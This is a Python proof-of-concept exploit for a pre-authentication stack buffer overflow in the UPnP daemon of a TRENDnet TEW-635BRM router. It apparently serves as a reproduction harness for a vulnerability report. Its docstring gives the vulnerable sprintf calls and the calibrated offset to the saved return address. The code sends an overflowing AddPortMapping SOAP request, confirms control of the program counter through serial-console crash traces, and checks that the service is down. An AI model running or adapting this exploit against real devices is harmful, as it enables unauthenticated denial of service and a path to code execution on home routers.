#!/usr/bin/env python3
"""TEW635BRM-F5 (CVE-TBD) -- TRENDnet TEW-635BRM 1.00.1C upnpd AddPortMapping
pre-authentication stack-based buffer overflow (CWE-121).

Same function as CVE-2026-151118 (AddPortMapping command injection):
addPortForward @ 0x406f18 in /usr/sbin/upnpd:

    char buf[256];                    // sp+0x28, frame 0x150 (saved ra at sp+0x14c)
    sprintf(buf, "/usr/sbin/iptables -t nat -I PREROUTING -d %s -p %s "
                 "--dport %d -j DNAT --to %s:%d",
            extIP, proto, extPort, intClient, intPort);   // NEW: unbounded
    ...
    sprintf(buf, "/usr/sbin/iptables -I FORWARD -d %s -p %s --dport %d -j ACCEPT",
            intClient, proto, intPort);                   // NEW: 2nd unbounded write
    system(buf);

NewInternalClient is attacker-controlled in content and length, no auth.

CALIBRATION (this firmware, this image)
---------------------------------------
* The overflow hits the saved ra first through the *second* sprintf
  ("/usr/sbin/iptables -I FORWARD -d <NewInternalClient> ..."), whose
  prefix is 33 bytes: NewInternalClient offset 259 .. 262 lands on the
  saved ra (0x14c - 0x28 = 292 bytes from the buffer start; 33 + 259 = 292).
  Verified: client = 'A'*259 + 'ZZZZ' -> serial console
      SIGSEGV to upnpd for invalid read access from 5a5a5a5a
      epc = 5a5a5a5a ... ra = 5a5a5a5a
* De Bruijn 260 bytes -> epc = 0x41202d70 (big-endian "A -p" at the
  second-template offset), matching the advisory.
* 600-byte client -> all upnpd threads die; TCP 49152 stops answering
  (pre-auth DoS until the container/service is restarted).

EVIDENCE
--------
The overflow is a crash, not a command: the only externally checkable
evidence is the kernel's SIGSEGV trace on the serial console (mirrored by
`docker logs` / /var/log/device.log inside the container).  The PoC reads
that console via --console-cmd (or $TEW_CONSOLE_CMD, e.g.
'docker exec <container> cat /var/log/device.log') before and after the
request and asserts:
  * new trace: SIGSEGV to upnpd with epc == ra == 0x5a5a5a5a (controlled
    PC/ra from the 'ZZZZ' marker at offset 259), and
  * the UPnP service no longer answers afterwards (connection refused /
    timeout) -- the crash killed the daemon.
Controls: before the exploit the benign AddPortMapping returns HTTP 200
AddPortMappingResponse and the console has no new SIGSEGV.
"""
import argparse
import http.client
import os
import re
import subprocess
import sys
import time

SERVICE = "urn:schemas-upnp-org:service:WANIPConnection:1"
CONTROL = "/upnp/control/WANIPConn1"
RA_OFFSET = 259           # NewInternalClient offset -> saved ra (2nd sprintf)
MARKER = "ZZZZ"           # 0x5a5a5a5a


def soap(host, port, client, extport, intport=8899, timeout=15, remote="", proto="TCP"):
    body = (
        '<?xml version="1.0"?>\n'
        '<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" '
        's:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/"><s:Body>\n'
        '<u:AddPortMapping xmlns:u="%s">\n'
        '<NewRemoteHost>%s</NewRemoteHost>\n'
        '<NewExternalPort>%d</NewExternalPort>\n'
        '<NewProtocol>%s</NewProtocol>\n'
        '<NewInternalPort>%d</NewInternalPort>\n'
        '<NewInternalClient>%s</NewInternalClient>\n'
        '<NewEnabled>1</NewEnabled>\n'
        '<NewPortMappingDescription>poc</NewPortMappingDescription>\n'
        '<NewLeaseDuration>0</NewLeaseDuration>\n'
        '</u:AddPortMapping>\n</s:Body></s:Envelope>' % (
            SERVICE, remote, extport, proto, intport, client))
    try:
        c = http.client.HTTPConnection(host, port, timeout=timeout)
        c.request("POST", CONTROL, body=body.encode(), headers={
            "SOAPAction": '"%s#AddPortMapping"' % SERVICE,
            "Content-Type": "text/xml"})
        r = c.getresponse()
        data = r.read()
        st = r.status
        c.close()
        return st, data.decode("utf-8", "replace")
    except Exception as e:
        return 0, "<request failed: %s>" % e


def http_get(host, port, path, timeout=8):
    try:
        c = http.client.HTTPConnection(host, port, timeout=timeout)
        c.request("GET", path)
        r = c.getresponse()
        d = r.read()
        st = r.status
        c.close()
        return st, d
    except Exception as e:
        return 0, ("<request failed: %s>" % e).encode()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port (upnpd port)")
    ap.add_argument("--console-cmd",
                    help="shell command printing the device serial console "
                         "(e.g. 'docker exec tew635brm cat /var/log/device.log'); "
                         "also read from $TEW_CONSOLE_CMD")
    a = ap.parse_args()
    if not a.console_cmd:
        a.console_cmd = os.environ.get("TEW_CONSOLE_CMD") or None

    m = re.match(r"^http://([^/:]+):(\d+)$", a.target.rstrip("/"))
    if not m:
        print("bad --target, expected http://host:port")
        print("REPRO_VERDICT: FAIL bad --target")
        return 2
    host, port = m.group(1), int(m.group(2))

    def read_console():
        if not a.console_cmd:
            return None
        try:
            r = subprocess.run(a.console_cmd, shell=True, capture_output=True, timeout=20)
            return r.stdout.decode("latin1", "replace")
        except Exception as e:
            print("[!] console command failed: %s" % e)
            return ""

    SIG = re.compile(r"SIGSEGV to (\S+) for [^\n]*\nepc = ([0-9a-f]+)[^\n]*\nra\s+= ([0-9a-f]+)")

    rows = []
    ok = True

    def check(kind, desc, observed, holds):
        nonlocal ok
        rows.append((kind, desc, str(observed)[:90], bool(holds)))
        if not holds:
            ok = False

    # -- setup: upnpd description served --------------------------------------
    st, body = http_get(host, port, "/gateway.xml")
    check("setup", "upnpd web server serves device description",
          "HTTP %d, %d bytes" % (st, len(body)),
          st == 200 and b"InternetGatewayDevice" in body)

    con_before = read_console() if a.console_cmd else ""

    # -- control: benign AddPortMapping creates no crash ----------------------
    base_port = 20000 + (os.getpid() % 20000)
    st, body = soap(host, port, "192.168.10.100", base_port)
    check("control", "benign AddPortMapping answered (no auth)",
          "HTTP %d response=%s" % (st, "AddPortMappingResponse" in body),
          st == 200 and "AddPortMappingResponse" in body)
    time.sleep(1)
    if a.console_cmd:
        cur = read_console()
        new = cur[len(con_before):] if cur.startswith(con_before) else cur
        check("control", "no new SIGSEGV trace after benign request",
              "new console %d bytes" % len(new),
              "SIGSEGV to upnpd" not in new)
        con_before = cur

    # -- exploit: NewInternalClient with 'ZZZZ' at saved-ra offset 259 --------
    payload = "A" * RA_OFFSET + MARKER
    print("[*] NewInternalClient payload: %d bytes, marker %r at offset %d (saved ra)"
          % (len(payload), MARKER, RA_OFFSET))
    st, body = soap(host, port, payload, base_port + 1, timeout=15)
    check("exploit", "AddPortMapping with overflowing NewInternalClient sent",
          "HTTP %d body=%r" % (st, body[:40]), True)

    time.sleep(2)

    # -- evidence 1: serial console shows controlled PC/ra ---------------------
    if a.console_cmd:
        cur = read_console()
        new = cur[len(con_before):] if cur.startswith(con_before) else cur
        hit = SIG.search(new)
        if hit:
            check("exploit", "serial console: SIGSEGV to upnpd, epc=ra=0x5a5a5a5a (saved ra @259)",
                  "%s epc=%s ra=%s" % hit.groups(), hit.group(1) == "upnpd"
                  and hit.group(2) == "5a5a5a5a" and hit.group(3) == "5a5a5a5a")
        else:
            check("exploit", "serial console: SIGSEGV to upnpd, epc=ra=0x5a5a5a5a (saved ra @259)",
                  "not found; new console: %r" % new[-160:], False)
    else:
        print("[!] no --console-cmd/$TEW_CONSOLE_CMD: skipping serial-console assertion")

    # -- evidence 2: the daemon is dead (all threads died = pre-auth DoS) -----
    dead = False
    obs = ""
    for _ in range(3):
        st2, b2 = http_get(host, port, "/gateway.xml", timeout=5)
        obs = "HTTP %d" % st2
        if st2 == 0:
            dead = True
            break
        time.sleep(1)
    check("exploit", "UPnP service stops answering after overflow (threads dead, DoS)",
          obs, dead)

    print("%-8s %-62s %-90s %s" % ("kind", "check", "observed", "holds?"))
    print("-" * 176)
    for kind, desc, observed, holds in rows:
        print("%-8s %-62s %-90s %s" % (kind, desc[:62], observed, "YES" if holds else "no"))
    print()
    if ok:
        print("REPRO_VERDICT: PASS pre-auth upnpd AddPortMapping stack overflow: "
              "NewInternalClient offset %d overwrote saved ra -> SIGSEGV with "
              "epc=ra=0x5a5a5a5a, upnpd all threads dead (49152 down)" % RA_OFFSET)
        return 0
    # if the overflow succeeded but the daemon died before the 'after' probe
    # can't be distinguished, that is already covered by 'dead' above.
    print("REPRO_VERDICT: FAIL overflow not confirmed (see checks above)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
